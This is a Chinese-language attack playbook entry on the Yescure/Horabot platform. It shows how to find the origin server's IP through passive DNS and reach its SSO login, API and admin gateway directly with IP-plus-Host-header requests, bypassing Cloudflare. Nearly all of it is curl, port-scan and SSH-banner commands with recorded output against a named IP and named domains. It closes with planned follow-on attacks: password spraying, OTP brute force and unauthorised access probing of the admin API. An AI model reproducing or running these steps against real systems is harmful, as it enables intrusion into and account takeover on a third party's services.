# Yescure/Horabot 平台源站 IP 暴露：IP+Host 绕过 Cloudflare 直达 SSO / admin 网关

## 0. 适用面
平台主域（auth.<主域>、api.<主域>、apiv2.<平台域>）挂 Cloudflare，但平台自有工具子域
（ipapi./gw./stat./push. 之类）的 A 记录直指自建源站。只要拿到该 IP，就能以
「URL=IP + Host=业务域名」的形态完全绕过 CF 的 WAF / 限速 / 521，直接打到源站 vhost。

特征指纹：源站 nginx/1.18.0 (Ubuntu)，同机 22 端口 OpenSSH 8.9p1 开放；
CF 侧响应带 cf-ray、server: cloudflare，源站侧两者都没有。

## 1. 先做对照（确认平时确实走 CF）
```bash
curl -sSI https://auth.<主域>/ | grep -Ei 'server|cf-ray'
# 期望：server: cloudflare / cf-ray: 8xxxxxxxx
```

## 2. 被动 DNS 找不在 CF 后的 A 记录
重点看平台自己在用的工具型子域（ipapi / gw / stat / push / callback），它们常绕过 CF 直连源站。
```bash
# hackertarget hostsearch（顺带返回 子域,IP）
curl -s 'https://api.hackertarget.com/hostsearch/?q=<平台域>'
# 实测命中：ipapi.xx88zz77.site,3.1.97.73

# Cloudflare DoH 复核
curl -s -H 'accept: application/dns-json' \
  'https://cloudflare-dns.com/dns-query?name=ipapi.xx88zz77.site&type=A'
# 判据：A = 源站 IP，且不在 Cloudflare 公布网段（104.x / 172.6x / 188.x 等）
```
其它可用源：rapiddns sameip 反查、crt.sh + 历史 A、证书 SAN 反查（知识库 id=94 / id=951）。

## 3. IP + Host 直连 SSO 登录门户
```bash
curl -sk -o /tmp/sso.html -w '%{http_code} %{size_download}\n' \
  https://3.1.97.73/ -H 'Host: auth.yescureapp.com'
# 实测：HTTP/2 200  25661B
#   <title>Dashboard - Yescure SSO</title>
#   server: nginx/1.18.0 (Ubuntu)   ← 无 cf-ray
```
判定：200 + 源站 Server + 无 cf-ray = 绕过成立。此时登录 POST、SSO 注册、
OTP 校验都能在无 WAF / 无限速的直连面上打。

## 4. 同源 API / OIDC 会话接口存活验证
```bash
curl -sk https://3.1.97.73/health -H 'Host: api.yescureapp.com'
# 实测：HTTP/2 200, content-type: text/plain, body: ok
#       并带 access-control-allow-credentials: true
```

## 5. admin API 鉴权网关直连
```bash
curl -sk -i https://3.1.97.73/api/fetchInfo -H 'Host: apiv2.xx88zz77.site'
# 实测：HTTP/2 302
#   Location: https://auth.yescureapp.com/login?return_to=...&error=Admin+session+is+required
#   响应头仍是 server: nginx/1.18.0 (Ubuntu)，非 CF
```
302 到 SSO 登录不是失败：说明 admin 网关本身可直连，只是缺会话。后续
口令喷洒 / 会话伪造 / OTP 爆破在这里打，不触发 CF 的 5 秒盾与 IP 级限速。

## 6. 源站主机面
```bash
naabu -host 3.1.97.73 -p 22,80,443
openssl s_client -connect 3.1.97.73:22 -brief </dev/null 2>&1 | head -2
# 实测：SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.18
```

## 7. 判据汇总
| 现象 | 结论 |
|---|---|
| 域名侧有 cf-ray + server: cloudflare | 常规流量走 CF |
| IP+Host 侧 200/302 且 server: nginx/1.18.0，无 cf-ray | 源站直连绕过成立 |
| 子域 A 记录落在自建段、非同 /29 邻居的 CDN 段 | 是现役源站而非废弃旧站 |
| 22 端口 OpenSSH 版本真实回显 | 同机即源站主机，排除反代到第三方的假象 |

## 8. 常见坑
1. **走代理**：本机系统代理/Clash 会按 Host 分流，把你送回 CF 边缘却看着像直连成功
   （知识库 id=28）。必须 `--noproxy '*'`，或在无代理出口复核。
2. **curl --resolve 端口陷阱**：URL 不带端口时 --resolve 静默失效、逃回真实 DNS
   （知识库 id=101）。要么 URL 明确带 :443，要么就在 URL 里写 IP + Host 头。
3. **SNI 问题**：`https://<IP>/` 的 SNI 是 IP。若 nginx 只按 SNI 分流且无 default_server，
   会得到 421/404。此时改 `curl -k --resolve <子域>:443:<IP> https://<子域>/`。
   证书不匹配一律 `-k`。
4. **Host 猜错**：只拿到 404/200 通用页，说明该 vhost 不存在。把被动 DNS 里的
   兄弟子域全部当 Host 打一遍，用 status+length 差分定位。
5. **废弃旧站误判**：源站与 CF 边缘取同一静态文件比 sha256，一致才是现役。

## 9. 后续可打面（本条目只证明暴露，不代表已拿下）
- SSO 登录 POST 口令喷洒（无 CF 限速）
- SSO 自助注册 → 内部账号 → 越权
- OTP / 短信验证码爆破（直连面无限速）
- admin API（apiv2）未授权/IDOR 逐接口探
